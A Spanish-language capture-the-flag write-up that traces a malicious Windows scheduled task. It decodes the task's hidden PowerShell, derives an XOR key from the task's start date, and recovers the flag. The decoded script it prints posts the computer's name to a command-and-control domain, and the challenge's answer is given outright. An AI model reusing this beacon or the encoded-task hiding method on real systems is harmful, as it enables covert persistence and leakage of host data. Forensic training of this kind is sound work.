---
title: "triage-alumbrado"
tags: [ctf, forense, malware, windows, powershell]
reto: "Tropical Adviento 4 - triage_alumbrado.zip"
pieza: "13/24 - queda"
---

# Reto 4 — `triage_alumbrado.zip` (tarea programada maliciosa)

| Dato | Valor |
|---|---|
| Categoría | Forense de Windows / Análisis de malware |
| Archivo | `triage_alumbrado.zip` |
| Flag | `TH{la_hora_del_alumbrado_72}` |
| Pieza | 13/24 → **"queda"** |

## Contenido del paquete

```
LEEME.txt
config/alumbrado.ini
registros/alumbrado_log.csv
registros/pfirewall.log
tareas/*.xml        (5 tareas programadas de Windows)
```

## Pasos

1. **El `.ini`** tenía un campo sospechoso:

```ini
patron_extra=YnFmZH58EHBoZmFxEh0S...
```

Al decodificarlo en Base64 no salía texto legible → hay una segunda capa de cifrado.

2. **Las tareas programadas**: 4 eran normales (encender/apagar árbol, sincronizar hora, respaldo).
   `ActualizarFocos.xml` era distinta: usuario no estándar y PowerShell con `-EncodedCommand` (Base64 + UTF-16LE). Es la forma clásica de ocultar comandos de la vista rápida y de los logs de texto plano.

3. **Decodificar el `-EncodedCommand`** (CyberChef: `From Base64` → `Decode text` UTF-16LE):

```powershell
$tarea  = Get-ScheduledTask -TaskPath '\Alumbrado\' -TaskName 'ActualizarFocos'
$inicio = [datetimeoffset]$tarea.Triggers[0].StartBoundary
$zona   = [TimeZoneInfo]::FindSystemTimeZoneById('Central America Standard Time')
$llave  = [Text.Encoding]::UTF8.GetBytes([TimeZoneInfo]::ConvertTime($inicio, $zona).ToString('yyyyMMddHHmm'))
$linea  = Get-Content 'C:\Alumbrado\alumbrado.ini' | Where-Object { $_ -like 'patron_extra=*' }
$datos  = [Convert]::FromBase64String($linea.Split('=', 2)[1])
$plano  = for ($i=0; $i -lt $datos.Length; $i++) { $datos[$i] -bxor $llave[$i % $llave.Length] }
Set-Content -Path 'C:\Alumbrado\efectos\patron_activo.txt' -Value ([Text.Encoding]::UTF8.GetString([byte[]]$plano))
Invoke-WebRequest -Uri 'https://traviesos-c2.lat/alumbrado/ok' -Method Post -Body $env:COMPUTERNAME -UseBasicParsing | Out-Null
Restart-Service -Name 'AlumbradoCtl' -Force
```

Dos cosas importantes:
- La clave sale de la **fecha de inicio de la propia tarea**, en hora de Centroamérica, formato `yyyyMMddHHmm` (12 dígitos).
- El malware manda el nombre del equipo al mismo dominio C2 del reto anterior.

4. **Calcular la clave**: `StartBoundary` era `2026-12-05T02:30:00-06:00`. El offset ya es -06:00 (Centroamérica), así que la hora no cambia. Clave:

```
202612050230
```

5. **Descifrar**: Base64 → bytes → XOR con la clave repetida.

```python
import base64

key = '202612050230'.encode()
raw = base64.b64decode('<valor de patron_extra>')
out = bytes(b ^ key[i % len(key)] for i, b in enumerate(raw))
print(out.decode(errors='replace'))
```

## Resultado

```
PATRON EXTRA - solo para el Jefe
Los relojes de la cabana marcan UTC-6: alla no hay horario de verano.
Secuencia: parpadeo SOS en el arbol grande, 3 veces por noche.
kit: TH{la_hora_del_alumbrado_72}
Pieza 13/24: queda
```

## Con CyberChef (sin programar)

Se resuelve casi entero en CyberChef. Solo la clave se calcula a mano.

**Parte 1 — leer el script ofuscado**

1. Abrir `ActualizarFocos.xml` y copiar el valor del argumento `-EncodedCommand`.
2. Pegarlo en CyberChef con esta receta:
   - **`From Base64`**: *Alphabet* `A-Za-z0-9+/=`.
   - **`Decode text`**: *Encoding* `UTF-16LE (1200)`.
3. Sale el script PowerShell. Ahí se lee cómo se arma la clave: fecha de inicio de la tarea, en hora de Centroamérica, formato `yyyyMMddHHmm`.

**Parte 2 — calcular la clave a mano**

- `StartBoundary` = `2026-12-05T02:30:00-06:00`. El offset ya es -06:00, así que no cambia la hora.
- Clave: `202612050230` (12 dígitos).

**Parte 3 — descifrar `patron_extra`**

4. Pegar el valor de `patron_extra` en CyberChef. Receta:
   - **`From Base64`**.
   - **`XOR`**: *Key* `202612050230`, *Key format* `UTF8`, *Scheme* `Standard`.
     CyberChef repite la clave en ciclo sola.
5. La salida es el texto con la flag y la pieza 13/24.

## Lección

> [!success]
> En malware de Windows, revisar siempre las tareas programadas en busca de `-EncodedCommand` o `-enc`. La clave de un cifrado "dinámico" puede salir de metadatos del propio sistema (fechas, nombres, IDs): leer la lógica completa antes de intentar descifrar.
